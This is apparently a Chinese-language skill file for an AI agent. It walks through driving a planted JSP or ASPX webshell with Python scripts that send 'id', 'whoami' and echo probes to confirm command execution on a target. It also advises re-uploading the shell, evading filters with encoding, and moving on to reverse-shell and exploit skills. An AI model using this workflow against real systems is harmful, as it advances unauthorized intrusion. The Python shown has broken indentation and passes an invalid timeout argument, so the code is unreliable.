---
name: verify_cmd_echo
description: 在获得命令执行入口（WebShell、RCE漏洞点、反序列化利用等）后，通过执行无害系统命令并验证回显内容，确认漏洞利用成功
---

# 命令回显验证

## 功能

通过执行无害系统命令并验证回显内容，确认漏洞利用成功和目标命令执行能力。

## 平台兼容性说明

| 平台 | 支持状态 | 验证命令 | 预期回显特征 |
|------|----------|----------|--------------|
| Linux | ✅ 完全支持 | `id`, `whoami`, `uname -a` | `uid=`, `root`, `Linux` |
| Windows | ✅ 完全支持 | `whoami`, `ver`, `echo %username%` | `nt authority`, `Windows`, `用户名` |
| 通用 | ✅ 完全支持 | `echo {random_str}` | 精确匹配随机字符串 |

## 前置条件

- 已获取命令执行入口（WebShell、RCE漏洞点、反序列化利用等）
- 目标网络可达

## 使用步骤

### 步骤 1: 平台探测

使用 `python_repl` 工具发送探测命令判断目标操作系统：

```python
import urllib.request
import urllib.parse

# Linux探测: id
for cmd in ['id', 'whoami', 'ver']:
    encoded = urllib.parse.quote(cmd)
    req = urllib.request.Request(f'http://{target_ip}:8080/shell.jsp?cmd={encoded}', timeout=10)
    try:
        resp = urllib.request.urlopen(req)
      content = resp.read().decode('utf-8', errors='ignore')
        print(f'[{cmd}] -> {content[:200]}')
        if 'uid=' in content or 'Linux' in content:
         print('平台判断: Linux')
            break
        elif 'Windows' in content or 'nt authority' in content.lower():
         print('平台判断: Windows')
      break
    except Exception as e:
     print(f'[{cmd}] error: {e}')
```

### 步骤 2: Linux 验证命令

```python
import urllib.request
import urllib.parse

cmds = ['id', 'whoami', 'uname -a']
for cmd in cmds:
    encoded = urllib.parse.quote(cmd)
    req = urllib.request.Request(f'http://{target_ip}:8080/shell.jsp?cmd={encoded}', timeout=10)
    try:
     resp = urllib.request.urlopen(req)
     print(f'[{cmd}] -> {resp.read().decode("utf-8", errors="ignore")}')
    except Exception as e:
     print(f'错误: {e}')
```

**成功标志**: 回显包含 `uid=` 或 `root` 或 `Linux`

### 步骤 3: Windows 验证命令

```python
import urllib.request
import urllib.parse

cmds = ['whoami', 'ver', 'echo %username%']
for cmd in cmds:
    encoded = urllib.parse.quote(cmd)
    req = urllib.request.Request(f'http://{target_ip}:8080/shell.aspx?cmd={encoded}', timeout=10)
    try:
        resp = urllib.request.urlopen(req)
    print(f'[{cmd}] -> {resp.read().decode("utf-8", errors="ignore")}')
    except Exception as e:
     print(f'错误: {e}')
```

**成功标志**: 回显包含 `\` 或 `Windows` 或 `nt authority`

### 步骤 4: 精确字符串验证（通用）

生成随机字符串，通过 `echo` 验证精确回显：

```python
import urllib.request
import urllib.parse
import uuid

random_str = str(uuid.uuid4())[:8]
cmd = f'echo {random_str}'
encoded = urllib.parse.quote(cmd)
req = urllib.request.Request(f'http://{target_ip}:8080/shell.jsp?cmd={encoded}', timeout=10)

try:
 resp = urllib.request.urlopen(req)
 content = resp.read().decode('utf-8', errors='ignore')
 if random_str in content:
  print(f'精确验证成功: 回显包含 {random_str}')
 else:
     print(f'验证失败: 未找到 {random_str}')
except Exception as e:
 print(f'错误: {e}')
```

## 验证失败判断标准

| 失败信号 | 说明 | 动作 |
|----------|------|------|
| 404/500 | WebShell不存在或触发异常 | 重新上传/换路径 |
| 空回显 | 命令执行但被过滤 | 尝试编码绕过 |
| 超时 | 网络问题或防火墙 | 重试3次，间隔2秒 |
| 无特征 | 回显不含预期字符串 | 换用其他验证命令 |

## 关联 Skill

- `tomcat_cve_2017_12615_put_rce`: JSP WebShell命令执行验证
- `file_upload_bypass`: 上传后WebShell验证
- `webshell_deploy`: 通用WebShell命令验证
- `verify_reverse_shell`: 回显验证后建立持久连接
- `verify_dnslog`: 无回显场景切换DNSLog验证
